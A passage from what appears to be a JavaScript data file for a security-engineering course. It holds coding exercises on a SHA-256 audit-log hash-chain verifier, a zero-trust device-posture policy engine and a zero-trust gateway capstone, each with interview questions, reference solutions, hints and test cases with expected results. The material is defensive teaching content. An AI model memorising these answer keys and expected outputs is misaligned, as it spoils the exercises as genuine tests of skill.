    else if (cp <= 0xffff) bytes.push(0xe0|(cp>>12),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
    else bytes.push(0xf0|(cp>>18),0x80|((cp>>12)&0x3f),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
  }
  const bitLen = bytes.length * 8; bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  return H.map(x => x.toString(16).padStart(8, '0')).join('');
}

/**
 * @param {Array<Object>} entries
 * @param {string} genesisHash
 */
function verifyAuditLogChain(entries, genesisHash) {
  // Implement cryptographic audit log hash-chain verifier
}`,
      referenceSolution: `function _sha256Hex(message) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = [];
  for (let i = 0; i < message.length; i++) {
    let cp = message.codePointAt(i); if (cp > 0xffff) i++;
    if (cp <= 0x7f) bytes.push(cp);
    else if (cp <= 0x7ff) bytes.push(0xc0|(cp>>6),0x80|(cp&0x3f));
    else if (cp <= 0xffff) bytes.push(0xe0|(cp>>12),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
    else bytes.push(0xf0|(cp>>18),0x80|((cp>>12)&0x3f),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
  }
  const bitLen = bytes.length * 8; bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  return H.map(x => x.toString(16).padStart(8, '0')).join('');
}

function verifyAuditLogChain(entries, genesisHash) {
  let expectedPrevHash = genesisHash;
  let expectedSeq = 1;
  for (const e of entries || []) {
    if (e.seq !== expectedSeq) {
      return { valid: false, brokenAtSeq: e.seq, reason: 'SEQUENCE_GAP', headHash: null };
    }
    if (e.prevHash !== expectedPrevHash) {
      return { valid: false, brokenAtSeq: e.seq, reason: 'BROKEN_PREV_HASH', headHash: null };
    }
    const computed = _sha256Hex(expectedPrevHash + '|' + e.seq + '|' + e.timestamp + '|' + JSON.stringify(e.payload));
    if (computed !== e.hash) {
      return { valid: false, brokenAtSeq: e.seq, reason: 'HASH_TAMPERED', headHash: null };
    }
    expectedPrevHash = e.hash;
    expectedSeq++;
  }
  return { valid: true, brokenAtSeq: null, reason: 'CHAIN_INTACT', headHash: expectedPrevHash };
}`,
      hints: [
        'Validate strictly consecutive <code>seq === expectedSeq</code> so deleted middle rows are caught cleanly.',
        'Hash the exact canonical concatenation <code>prevHash + "|" + seq + "|" + timestamp + "|" + JSON.stringify(payload)</code>.'
      ],
      tests: [
        {
          description: 'Verifies intact 3-entry financial audit ledger chain cleanly',
          input: [
            [
              {
                seq: 1,
                timestamp: 1700000001,
                payload: { actor: 'u1', action: 'LOGIN' },
                prevHash: '0000000000000000000000000000000000000000000000000000000000000000',
                hash: '6282f27889469de9e66c30cc4bc0d5032bde42f1899546ae91e73c91785a5328'
              },
              {
                seq: 2,
                timestamp: 1700000005,
                payload: { actor: 'u1', action: 'WIRE_APPROVE' },
                prevHash: '6282f27889469de9e66c30cc4bc0d5032bde42f1899546ae91e73c91785a5328',
                hash: 'aab6eff3a88a53df7c2f85edff213d39ec43911d62f6e6053437f974b4c33bfd'
              },
              {
                seq: 3,
                timestamp: 1700000010,
                payload: { actor: 'admin', action: 'KEY_ROTATE' },
                prevHash: 'aab6eff3a88a53df7c2f85edff213d39ec43911d62f6e6053437f974b4c33bfd',
                hash: '7708e53bc23bf876a148783e97f5b208f0ceffa3048693371e055088ba003015'
              }
            ],
            '0000000000000000000000000000000000000000000000000000000000000000'
          ],
          expected: {
            valid: true,
            brokenAtSeq: null,
            reason: 'CHAIN_INTACT',
            headHash: '7708e53bc23bf876a148783e97f5b208f0ceffa3048693371e055088ba003015'
          }
        },
        {
          description: 'Catches historical payload modification at entry 2',
          input: [
            [
              {
                seq: 1,
                timestamp: 1700000001,
                payload: { actor: 'u1', action: 'LOGIN' },
                prevHash: '0000000000000000000000000000000000000000000000000000000000000000',
                hash: '6282f27889469de9e66c30cc4bc0d5032bde42f1899546ae91e73c91785a5328'
              },
              {
                seq: 2,
                timestamp: 1700000005,
                payload: { actor: 'u1', action: 'WIRE_DENY' },
                prevHash: '6282f27889469de9e66c30cc4bc0d5032bde42f1899546ae91e73c91785a5328',
                hash: 'aab6eff3a88a53df7c2f85edff213d39ec43911d62f6e6053437f974b4c33bfd'
              }
            ],
            '0000000000000000000000000000000000000000000000000000000000000000'
          ],
          expected: { valid: false, brokenAtSeq: 2, reason: 'HASH_TAMPERED', headHash: null }
        },
        {
          description: 'Detects deleted audit row via seq gap',
          input: [
            [
              {
                seq: 1,
                timestamp: 1700000001,
                payload: { actor: 'u1', action: 'LOGIN' },
                prevHash: '0000000000000000000000000000000000000000000000000000000000000000',
                hash: '6282f27889469de9e66c30cc4bc0d5032bde42f1899546ae91e73c91785a5328'
              },
              {
                seq: 3,
                timestamp: 1700000010,
                payload: { actor: 'admin', action: 'KEY_ROTATE' },
                prevHash: 'aab6eff3a88a53df7c2f85edff213d39ec43911d62f6e6053437f974b4c33bfd',
                hash: '7708e53bc23bf876a148783e97f5b208f0ceffa3048693371e055088ba003015'
              }
            ],
            '0000000000000000000000000000000000000000000000000000000000000000'
          ],
          expected: { valid: false, brokenAtSeq: 3, reason: 'SEQUENCE_GAP', headHash: null }
        }
      ]
    },
    {
      id: 'sec-49',
      title: 'Zero-Trust Continuous Device Posture & Risk Policy Engine',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Beyond Perimeter Firewalls: BeyondCorp / Zero-Trust Continuous Evaluation</h4>
<p>Traditional VPN architecture treats everyone inside the VPN as implicitly trusted—giving attackers who steal one laptop full lateral reach. <strong>Zero-Trust Architecture (NIST SP 800-207)</strong> evaluates <em>every</em> request continuously using user identity + <strong>device posture</strong> (MDM enrollment, FileVault/BitLocker disk encryption, OS patch recency) + <strong>session anomaly signals</strong> (impossible travel velocity, Tor/anonymous proxy, risk score) yielding three crisp outcomes: <code>ALLOW</code>, <code>STEP_UP_MFA</code>, or <code>DENY</code>.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Conditional Access & Device Posture Policy Before Admin Microflows',
        explanation: 'Never equate VPN connection with high trust; require Entra/Okta Conditional Access claims (compliant MDM device + phishing-resistant MFA + non-anomalous IP) on every privileged Mendix session.'
      },
      interviewQuestion: {
        targetFirms: 'Google (BeyondCorp), Cloudflare, Palo Alto Networks, Zscaler',
        question: 'Contrast traditional VPN perimeter trust with Google BeyondCorp Zero-Trust, and explain how impossible travel + device posture yield step-up vs hard deny.',
        whatInterviewerExpects: 'VPN trusts network location permanently once authenticated; Zero-Trust removes implicit network trust and scores device health (MDM, encryption, patches) + context continuously per request. Unmanaged/unencrypted/compromised devices fail closed (DENY); borderline drift (stale patch or elevated risk) triggers STEP_UP_MFA.',
        trapToAvoid: 'Assuming Zero-Trust is a single product rather than an identity + posture + least-privilege continuous verification architecture.',
        modelAnswer: '<p><strong>Zero-Trust</strong> strips privileged trust from IP networks/VPNs. Every request runs through a policy decision point evaluating device posture (MDM compliance, full-disk encryption, OS patch age) and live anomaly signals (impossible travel speed, risk score). Hard failures (unmanaged or unencrypted endpoints, impossible travel) <code>DENY</code> immediately; moderate risk (unverified session MFA or slightly stale OS patch) enforces <code>STEP_UP_MFA</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why Zero-Trust Continuous Device Posture &amp; Risk Scoring Exists</h4>",
        "<p>Traditional corporate security relied on the \"castle-and-moat\" VPN model: once you connected to the company VPN, every internal app trusted you completely. Today, laptops get stolen in coffee shops, session cookies get phished, and engineers work everywhere. <strong>Zero-Trust Architecture (NIST SP 800-207 / Google BeyondCorp)</strong> removes all implicit trust from IP addresses or VPNs!</p>",
        "<h4>How Continuous Evaluation Works on Every Request</h4>",
        "<p>Instead of checking security only once at 9 AM login, a Zero-Trust Policy Engine checks BOTH <strong>who you are</strong> AND <strong>your device health + live risk context</strong> on every sensitive action:</p>",
        "<ul>",
        "  <li><strong>Hard DENY (Fail Closed):</strong> Unmanaged laptop, unencrypted hard drive, disabled firewall, or impossible travel (logging in from London and Tokyo 10 minutes apart).</li>",
        "  <li><strong>STEP-UP MFA:</strong> Legitimate managed laptop whose OS patches are slightly behind or whose anomaly score is elevated—ask for a fresh FIDO2/TOTP tap before proceeding!</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Check hard device &amp; anomaly gates first (<code>DENY</code>):</strong> Fail closed if <code>!mdmManaged</code>, <code>!diskEncrypted</code>, <code>impossibleTravel</code>, or <code>riskScore &gt;= denyRiskThreshold</code>.</li>",
        "  <li><strong>Check moderate risk / freshness triggers (<code>STEP_UP_MFA</code>):</strong> Require step-up if <code>!mfaVerified</code> (when required), OS patch age exceeds policy, or <code>riskScore &gt;= stepUpRiskThreshold</code>.</li>",
        "  <li><strong>Permit only when all posture &amp; session checks pass cleanly.</strong></li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Never grant elevated Mendix admin or treasury capabilities purely because traffic arrives from a corporate IP range or VPN. Integrate Mendix SSO with Okta/Microsoft Entra Conditional Access policies verifying MDM compliance, BitLocker/FileVault encryption, and phishing-resistant MFA claims.",
        inFullStack: "Full-stack Zero-Trust gateways combine device posture signals (MDM attestations / mTLS device certs), risk telemetry (impossible travel, IP reputation), and policy thresholds on every sensitive API call.",
        mentalBridge: "VPNs ask \"Are you inside the building network?\" Zero-Trust asks \"Is your identity verified, your laptop encrypted and patched, and your behavior physically plausible right now?\""
      },
      realtimeExample: {
        title: "NexusTrade Zero-Trust Privileged Action Context Gate",
        scenario: "Before an institutional ops engineer approves a margin-limit change on NexusTrade, the gateway evaluates live MDM posture, disk encryption, OS patch staleness, and impossible-travel flags.",
        code: [
          "export function checkZeroTrustPosture(ctx, policy) {",
          "  if (!ctx.device.mdmManaged || !ctx.device.diskEncrypted || ctx.signals.impossibleTravel) {",
          "    return { decision: 'DENY', reason: 'UNTRUSTED_DEVICE_OR_ANOMALY' };",
          "  }",
          "  if (ctx.signals.riskScore >= policy.denyRiskThreshold) {",
          "    return { decision: 'DENY', reason: 'CRITICAL_RISK_SCORE' };",
          "  }",
          "  const needsStepUp =",
          "    !ctx.session.mfaVerified ||",
          "    ctx.device.osPatchAgeDays > policy.maxPatchAgeDays ||",
          "    ctx.signals.riskScore >= policy.stepUpRiskThreshold;",
          "",
          "  if (needsStepUp) {",
          "    return { decision: 'STEP_UP_MFA', reason: 'ELEVATED_RISK_OR_STALE_POSTURE' };",
          "  }",
          "  return { decision: 'ALLOW', reason: 'POSTURE_AND_SESSION_TRUSTED' };",
          "}"
        ].join('\n'),
        walkthrough: "Notice the strict priority order: hard posture failures (unencrypted disk, unmanaged endpoint, impossible travel) return <code>DENY</code> immediately (never offering MFA to an unmanaged attacker box!), whereas borderline conditions safely prompt <code>STEP_UP_MFA</code>."
      },
      interviewQuestions: [
        {
          targetFirms: "Google (BeyondCorp), Cloudflare, Palo Alto Networks, Zscaler",
          question: "Contrast traditional VPN perimeter trust with Google BeyondCorp Zero-Trust, and explain how impossible travel + device posture yield step-up vs hard deny.",
          whatInterviewerExpects: "VPN trusts network location permanently once authenticated; Zero-Trust removes implicit network trust and scores device health (MDM, encryption, patches) + context continuously per request. Unmanaged/unencrypted/compromised devices fail closed (DENY); borderline drift (stale patch or elevated risk) triggers STEP_UP_MFA.",
          trapToAvoid: "Assuming Zero-Trust is a single product rather than an identity + posture + least-privilege continuous verification architecture.",
          modelAnswer: "<p><strong>Zero-Trust</strong> strips privileged trust from IP networks/VPNs. Every request runs through a policy decision point evaluating device posture (MDM compliance, full-disk encryption, OS patch age) and live anomaly signals (impossible travel speed, risk score). Hard failures (unmanaged or unencrypted endpoints, impossible travel) <code>DENY</code> immediately; moderate risk (unverified session MFA or slightly stale OS patch) enforces <code>STEP_UP_MFA</code>.</p>"
        },
        {
          targetFirms: "Google (BeyondCorp), Cloudflare, Zscaler",
          question: "Why must a Zero-Trust engine NEVER rely on client-reported JSON headers like <code>X-Device-Encrypted: true</code> from the browser?",
          whatInterviewerExpects: "Attackers using curl/Burp can trivially forge any JSON or HTTP header! Device posture must come from cryptographically attested sources: MDM-issued device mTLS certificates, CrowdStrike/Intune signed SAML/OIDC IdP claims, or hardware TPM attestations.",
          trapToAvoid: "Trusting browser User-Agent strings or client-supplied posture flags.",
          modelAnswer: "<p>Client-supplied HTTP headers or browser JavaScript flags are completely spoofable in 5 seconds with curl. Genuine Zero-Trust posture comes from out-of-band MDM APIs (Intune/Jamf/Kandji) synced with your IdP, hardware TPM/mTLS device certificates pushed by MDM, or EDR posture assertions signed by the IdP.</p>"
        },
        {
          targetFirms: "Palo Alto Networks, Okta",
          question: "How do you handle a legitimate executive traveling internationally with a brand-new hotel VPN IP without accidentally locking them out under Impossible Travel rules?",
          whatInterviewerExpects: "Distinguish obvious VPN hops from true simultaneous geo-anomalies (checking corporate VPN ASN allowlists and FIDO2 passkey presence), and prefer hardware-key <code>STEP_UP_MFA</code> or out-of-band push verification for borderline geo changes rather than silent unrecoverable bans.",
          trapToAvoid: "Treating every GeoIP change across known corporate VPNs as an immediate hard ban.",
          modelAnswer: "<p>Combine GeoIP velocity checks with ASN/known-VPN classification and phishing-resistant authenticator checks: known corporate VPN exits downgrade hard velocity alerts to <code>STEP_UP_MFA</code> (requiring a physical FIDO2 tap, which remote credential thieves cannot fake), while simultaneous active sessions across continents still trigger hard revocation.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateZeroTrustRequest(ctx, policy)</code>.</p>
<ul>
  <li><code>ctx</code>: <code>{ device: { managed: boolean, diskEncrypted: boolean, osPatchAgeDays: number }, session: { mfaRecent: boolean, impossibleTravel: boolean, riskScore: number } }</code></li>
  <li><code>policy</code>: <code>{ maxPatchAgeDays: number, stepUpRiskThreshold: number, denyRiskThreshold: number }</code></li>
  <li>Hard DENY conditions (collect all triggered into <code>reasons</code>):
    <ul>
      <li><code>!device.managed</code> → <code>'UNMANAGED_DEVICE'</code></li>
      <li><code>!device.diskEncrypted</code> → <code>'DISK_NOT_ENCRYPTED'</code></li>
      <li><code>session.impossibleTravel</code> → <code>'IMPOSSIBLE_TRAVEL'</code></li>
      <li><code>session.riskScore &gt;= policy.denyRiskThreshold</code> → <code>'CRITICAL_RISK_SCORE'</code></li>
    </ul>
    If any hard deny reason exists → return <code>{ decision: 'DENY', reasons }</code>.
  </li>
  <li>Step-Up MFA conditions (collect into <code>reasons</code>):
    <ul>
      <li><code>device.osPatchAgeDays &gt; policy.maxPatchAgeDays</code> → <code>'STALE_OS_PATCH'</code></li>
      <li><code>session.riskScore &gt;= policy.stepUpRiskThreshold</code> → <code>'ELEVATED_RISK_SCORE'</code></li>
      <li><code>!session.mfaRecent</code> → <code>'STALE_MFA_SESSION'</code></li>
    </ul>
    If any step-up reason exists → return <code>{ decision: 'STEP_UP_MFA', reasons }</code>.
  </li>
  <li>Otherwise return <code>{ decision: 'ALLOW', reasons: ['POSTURE_VERIFIED'] }</code>.</li>
</ul>`,
      functionName: 'evaluateZeroTrustRequest',
      starterCode: `/**
 * @param {Object} ctx
 * @param {Object} policy
 */
function evaluateZeroTrustRequest(ctx, policy) {
  // Implement BeyondCorp continuous Zero-Trust policy decision point
}`,
      referenceSolution: `function evaluateZeroTrustRequest(ctx, policy) {
  const d = ctx.device || {};
  const s = ctx.session || {};
  const denyReasons = [];

  if (!d.managed) denyReasons.push('UNMANAGED_DEVICE');
  if (!d.diskEncrypted) denyReasons.push('DISK_NOT_ENCRYPTED');
  if (s.impossibleTravel) denyReasons.push('IMPOSSIBLE_TRAVEL');
  if (s.riskScore >= policy.denyRiskThreshold) denyReasons.push('CRITICAL_RISK_SCORE');
  if (denyReasons.length > 0) {
    return { decision: 'DENY', reasons: denyReasons };
  }

  const stepUpReasons = [];
  if (d.osPatchAgeDays > policy.maxPatchAgeDays) stepUpReasons.push('STALE_OS_PATCH');
  if (s.riskScore >= policy.stepUpRiskThreshold) stepUpReasons.push('ELEVATED_RISK_SCORE');
  if (!s.mfaRecent) stepUpReasons.push('STALE_MFA_SESSION');
  if (stepUpReasons.length > 0) {
    return { decision: 'STEP_UP_MFA', reasons: stepUpReasons };
  }

  return { decision: 'ALLOW', reasons: ['POSTURE_VERIFIED'] };
}`,
      hints: [
        'Evaluate hard integrity/compromise blockers (unmanaged, unencrypted, impossible travel, critical risk) strictly before step-up checks.',
        'Collect all reasons in deterministic order for SOC SIEM observability.'
      ],
      tests: [
        {
          description: 'Approves MDM-managed encrypted patched device with fresh MFA and low risk',
          input: [
            { device: { managed: true, diskEncrypted: true, osPatchAgeDays: 5 }, session: { mfaRecent: true, impossibleTravel: false, riskScore: 10 } },
            { maxPatchAgeDays: 14, stepUpRiskThreshold: 50, denyRiskThreshold: 85 }
          ],
          expected: { decision: 'ALLOW', reasons: ['POSTURE_VERIFIED'] }
        },
        {
          description: 'Requires STEP_UP_MFA when managed encrypted device has elevated risk or stale OS patch',
          input: [
            { device: { managed: true, diskEncrypted: true, osPatchAgeDays: 21 }, session: { mfaRecent: true, impossibleTravel: false, riskScore: 60 } },
            { maxPatchAgeDays: 14, stepUpRiskThreshold: 50, denyRiskThreshold: 85 }
          ],
          expected: { decision: 'STEP_UP_MFA', reasons: ['STALE_OS_PATCH', 'ELEVATED_RISK_SCORE'] }
        },
        {
          description: 'Hard DENYs unencrypted endpoint exhibiting impossible travel',
          input: [
            { device: { managed: true, diskEncrypted: false, osPatchAgeDays: 1 }, session: { mfaRecent: true, impossibleTravel: true, riskScore: 40 } },
            { maxPatchAgeDays: 14, stepUpRiskThreshold: 50, denyRiskThreshold: 85 }
          ],
          expected: { decision: 'DENY', reasons: ['DISK_NOT_ENCRYPTED', 'IMPOSSIBLE_TRAVEL'] }
        }
      ]
    },
    {
      id: 'sec-50',
      title: 'Capstone 5: NexusTrade Zero-Trust Security Gateway',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Expert',
      xp: 250,
      conceptExplanation: `<h4>Capstone 5 Architecture: End-to-End Zero-Trust &amp; Defense-in-Depth Request Pipeline</h4>
<p>Production security is never a single check—it is an ordered, fail-closed pipeline where each layer validates what the previous layer established:</p>
<ol>
  <li><strong>Layer 1 — Transport Origin / CORS Policy:</strong> Enforce exact origin allowlisting (never allow <code>null</code> or blind reflection).</li>
  <li><strong>Layer 2 — Strict JWT Verification + <code>jti</code> Revocation List:</strong> Enforce <code>alg === 'HS256'</code>, constant-time HMAC verification, strict <code>iss</code>/<code>aud</code>/<code>exp</code> checks, and reject revoked token <code>jti</code>s.</li>
  <li><strong>Layer 3 — Multi-Tenant Boundary + RBAC + ABAC Clearance:</strong> Match <code>routeTenantId === claims.tenantId</code>, traverse <code>roleGraph</code> permissions with cycle protection, and enforce clearance rank <code>claims.clearance &gt;= request.resourceClassification</code>.</li>
  <li><strong>Layer 4 — Tamper-Evident Audit Hash Append:</strong> Record EVERY allowed OR blocked security decision into an append-only SHA-256 hash chain!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: End-to-End Published REST Security Microflow + Proxy Gateway',
        explanation: 'Unifies CORS allowlisting, OIDC/JWT validation, JTI session revocation, multi-tenant XPath boundaries, role-module permissions, and immutable AuditTrail hashing into one fail-closed entry gate.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Cloudflare, Google (BeyondCorp), Coinbase',
        question: 'Design the exact ordered execution pipeline of a stateless/stateful hybrid Zero-Trust API Gateway handling CORS, JWT validation, JTI revocation, multi-tenancy, RBAC/ABAC, and tamper-evident auditing.',
        whatInterviewerExpects: 'Validate Origin/CORS first; verify HS256/RS256 signature and iss/aud/exp before trusting any claims; check jti denylist in fast store; enforce tenantId isolation BEFORE role/clearance evaluation; log every grant/deny cryptographically into a hash chain.',
        trapToAvoid: 'Trusting tenantId from path/query params instead of verified JWT claims, or writing audit logs ONLY on successful requests.',
        modelAnswer: '<p>A production Zero-Trust Gateway enforces fail-closed layering: (1) Origin/CORS allowlist check, (2) strict JWT signature + <code>iss</code>/<code>aud</code>/<code>exp</code> + <code>jti</code> denylist lookup, (3) tenant boundary check binding <code>routeTenantId</code> to signed <code>claims.tenantId</code>, (4) cycle-safe hierarchical RBAC + classification clearance ABAC, and (5) unconditional SHA-256 hash-chained audit record emission for both permits and denials.</p>'
      },
      beginnerGuide: [
        "<h4>Why an Ordered Zero-Trust Gateway Pipeline Exists</h4>",
        "<p>Real production breaches rarely happen because a company had zero security—they happen because security layers were applied in the <strong>wrong order</strong> or failed open! For example, checking RBAC roles BEFORE verifying the JWT signature trusts forged roles; checking tenant access from a URL param instead of signed JWT claims enables cross-tenant leaks; and logging audits ONLY on 200 OK hides the exact brute-force probes attacking your API!</p>",
        "<h4>How NexusTrade's 6-Layer Security Gateway Protects Every Request</h4>",
        "<ol>",
        "  <li><strong>Layer 1 — Origin &amp; CORS Gate:</strong> Reject untrusted browser origins immediately before wasting crypto/DB cycles.</li>",
        "  <li><strong>Layer 2 — Strict JWT Verification:</strong> Reject <code>alg: none</code>, invalid signatures, wrong <code>iss</code>/<code>aud</code>, or expired <code>exp</code> BEFORE trusting any claim inside the token!</li>",
        "  <li><strong>Layer 3 — Hybrid Session Revocation:</strong> Check the token's <code>jti</code> against the active revocation denylist so logged-out sessions die instantly.</li>",
        "  <li><strong>Layer 4 — Tenant Isolation:</strong> Enforce <code>routeTenantId === claims.tenantId</code> before running business role checks.</li>",
        "  <li><strong>Layer 5 — Hierarchical RBAC + ABAC Clearance:</strong> Resolve role permissions safely (cycle-protected) and check resource classification clearance.</li>",
        "  <li><strong>Layer 6 — Unconditional Tamper-Evident Audit Chain:</strong> Emit a SHA-256 hash-chained audit record for <strong>BOTH permits AND denials</strong>!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "In a monolith Mendix app, CORS, session cookies, tenant XPaths, role security, and AuditTrail live scattered across Cloud settings, Domain Model, and Microflow rules. Building an explicit Zero-Trust Gateway unifies all six defenses into one deterministic, auditable, fail-closed pipeline protecting both React frontends and headless APIs.",
        inFullStack: "Production full-stack gateways (Node.js/Fastify/Next.js + Redis + PostgreSQL + KMS) compose CORS allowlists, JWKS/JWT verification, <code>jti</code> revocation, multi-tenant RLS context, RBAC/ABAC policy enforcement, and SHA-256 audit chaining at the perimeter.",
        mentalBridge: "Security is an ordered chain of fail-closed gates: never inspect claims before verifying signatures, never run RBAC before locking the tenant boundary, and never return a decision—allow or deny—without sealing an audit hash."
      },
      realtimeExample: {
        title: "NexusTrade Enterprise Production Gateway Orchestrator",
        scenario: "Every API route on NexusTrade Enterprise executes an ordered, fail-closed security pipeline returning uniform HTTP statuses (403/401/200) alongside a cryptographic SHA-256 audit ledger entry for compliance.",
        code: [
          "export async function nexusZeroTrustPipeline(gatewayCfg, req, auditChain) {",
          "  // 1. CORS & Origin Allowlist",
          "  if (!gatewayCfg.allowedOrigins.includes(req.origin)) {",
          "    return auditAndRespond(auditChain, 403, 'DENY', 'ORIGIN_FORBIDDEN', req);",
          "  }",
          "  // 2. Strict JWT Signature + iss/aud/exp (before trusting claims!)",
          "  const claims = verifyStrictJwtOrNull(req.token, gatewayCfg);",
          "  if (!claims) return auditAndRespond(auditChain, 401, 'DENY', 'INVALID_JWT', req);",
          "",
          "  // 3. Instant jti Revocation Check",
          "  if (await gatewayCfg.isJtiRevoked(claims.jti)) {",
          "    return auditAndRespond(auditChain, 401, 'DENY', 'TOKEN_REVOKED', req, claims);",
          "  }",
          "  // 4. Tenant Boundary Isolation",
          "  if (req.routeTenantId !== claims.tenantId) {",
          "    return auditAndRespond(auditChain, 403, 'DENY', 'CROSS_TENANT_DENIED', req, claims);",
          "  }",
          "  // 5. Hierarchical RBAC + Clearance ABAC",
          "  const okRbac = hasPermission(claims.roles, gatewayCfg.roleGraph, req.requiredPermission);",
          "  if (!okRbac || claims.clearance < req.resourceClassification) {",
          "    return auditAndRespond(auditChain, 403, 'DENY', 'POLICY_DENIED', req, claims);",
          "  }",
          "  // 6. Emit Tamper-Evident Audit Hash on Permit",
          "  return auditAndRespond(auditChain, 200, 'ALLOW', 'AUTHORIZED', req, claims);",
          "}"
        ].join('\n'),
        walkthrough: "Every single exit path—whether early 401/403 denial or final 200 allow—routes through <code>auditAndRespond</code> to advance the SHA-256 hash chain, ensuring SOC2 auditors see every rejected probing attempt as well as every authorized trade."
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Cloudflare, Google (BeyondCorp), Coinbase",
          question: "Design the exact ordered execution pipeline of a stateless/stateful hybrid Zero-Trust API Gateway handling CORS, JWT validation, JTI revocation, multi-tenancy, RBAC/ABAC, and tamper-evident auditing.",
          whatInterviewerExpects: "Validate Origin/CORS first; verify HS256/RS256 signature and iss/aud/exp before trusting any claims; check jti denylist in fast store; enforce tenantId isolation BEFORE role/clearance evaluation; log every grant/deny cryptographically into a hash chain.",
          trapToAvoid: "Trusting tenantId from path/query params instead of verified JWT claims, or writing audit logs ONLY on successful requests.",
